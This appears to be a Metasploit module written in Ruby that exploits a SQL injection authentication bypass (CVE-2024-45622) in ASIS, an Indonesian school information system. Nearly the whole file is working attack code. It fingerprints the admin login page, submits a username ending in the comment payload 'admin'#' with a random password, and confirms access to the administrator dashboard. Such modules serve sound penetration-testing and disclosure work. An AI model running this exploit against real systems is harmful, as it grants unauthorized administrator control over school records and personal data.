##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'ASIS (Aplikasi Sistem Sekolah) CodeIgniter SQL Injection Authentication Bypass',
        'Description' => %q{
          ASIS (Aplikasi Sistem Sekolah) is an Indonesian school information system built on
          CodeIgniter 3. Versions 3.0.0 through 3.2.0 pass the `username` parameter of the
          administrator login form at /asispanel/login/cek directly into a SQL query.

          An unauthenticated attacker can submit a username such as `admin'#` together with
          any password, comment out the password comparison and obtain an authenticated
          administrator session without valid credentials.
        },
        'Author' => [
          'atoz-chevara', # vulnerability discovery and PoC (Packet Storm 181355)
          'atoz-chevara'  # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2024-45622'],
          ['URL', 'https://nvd.nist.gov/vuln/detail/CVE-2024-45622'],
          ['GHSA', 'GHSA-8hxv-6g4p-2w59'],
          ['PACKETSTORM', '181355'],
          ['URL', 'https://github.com/atoz-chevara/cve/blob/main/2024/ASIS_AplikasiSistemSekolah_Using_CodeIgniter3-SQL_Injection_Authentication_Bypass.md']
        ],
        'DisclosureDate' => '2024-09-02',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS],
          'Reliability' => [REPEATABLE_SESSION]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to ASIS', '/']),
        OptString.new('USERNAME', [true, 'The administrator username to impersonate', 'admin']),
        OptString.new('INJECTION', [true, 'The SQL injection suffix appended to the username', "'#"])
      ]
    )
  end

  def check
    res = send_request_cgi(
      {
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'asispanel'),
        'keep_cookies' => true
      }
    )

    return Exploit::CheckCode::Unknown('No response from the ASIS login page') unless res

    if asis_login_page?(res)
      report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http')
      return Exploit::CheckCode::Detected('ASIS login page detected')
    end

    # Some builds redirect /asispanel to /asispanel/login
    res = send_request_cgi(
      {
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'asispanel', 'login'),
        'keep_cookies' => true
      }
    )

    return Exploit::CheckCode::Unknown('No response from the ASIS login page') unless res

    if asis_login_page?(res)
      report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http')
      return Exploit::CheckCode::Detected('ASIS login page detected')
    end

    Exploit::CheckCode::Safe('The target does not appear to be running ASIS')
  end

  def run
    username = datastore['USERNAME']
    injection = datastore['INJECTION']
    password = Rex::Text.rand_text_alphanumeric(12)

    print_status("Attempting an authentication bypass as '#{username}' using username \"#{username}#{injection}\" ...")

    res = send_request_cgi(
      {
        'method' => 'POST',
        'uri' => normalize_uri(target_uri.path, 'asispanel', 'login', 'cek'),
        'ctype' => 'application/x-www-form-urlencoded',
        'vars_post' => {
          'username' => "#{username}#{injection}",
          'password' => password,
          'submit' => 'LOGIN'
        },
        'keep_cookies' => true
      }
    )

    fail_with(Failure::Unreachable, 'No response to the login request') unless res
    fail_with(Failure::NotVulnerable, "The login request was rejected with HTTP #{res.code}") unless login_accepted?(res)

    home = send_request_cgi(
      {
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'asispanel', 'home'),
        'keep_cookies' => true
      }
    )

    unless home
      fail_with(Failure::Unreachable, 'No response from /asispanel/home after the injected login')
    end

    unless home.code == 200 && dashboard_page?(home.body.to_s)
      fail_with(Failure::NotVulnerable, 'Injected login did not grant access to the administrator dashboard')
    end

    print_good("Authentication bypass successful, the administrator dashboard is accessible as '#{username}'")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'ASIS CodeIgniter SQL Injection Authentication Bypass',
      refs: references,
      info: "Authenticated as '#{username}' by injecting \"#{username}#{injection}\" into the username field of /asispanel/login/cek"
    )
  end

  def asis_login_page?(res)
    return false unless [200, 302, 307].include?(res.code)

    body = res.body.to_s
    body.match?(/Aplikasi Sistem Sekolah/i) && body.match?(%r{asispanel/login/cek}i)
  end

  def login_accepted?(res)
    return true if [301, 302, 303, 307].include?(res.code)
    return true if res.headers['Location'].to_s.match?(%r{asispanel/(home|dashboard)}i)

    dashboard_page?(res.body.to_s)
  end

  def dashboard_page?(body)
    body.match?(/logout/i) && body.match?(/dashboard|selamat datang/i)
  end
end
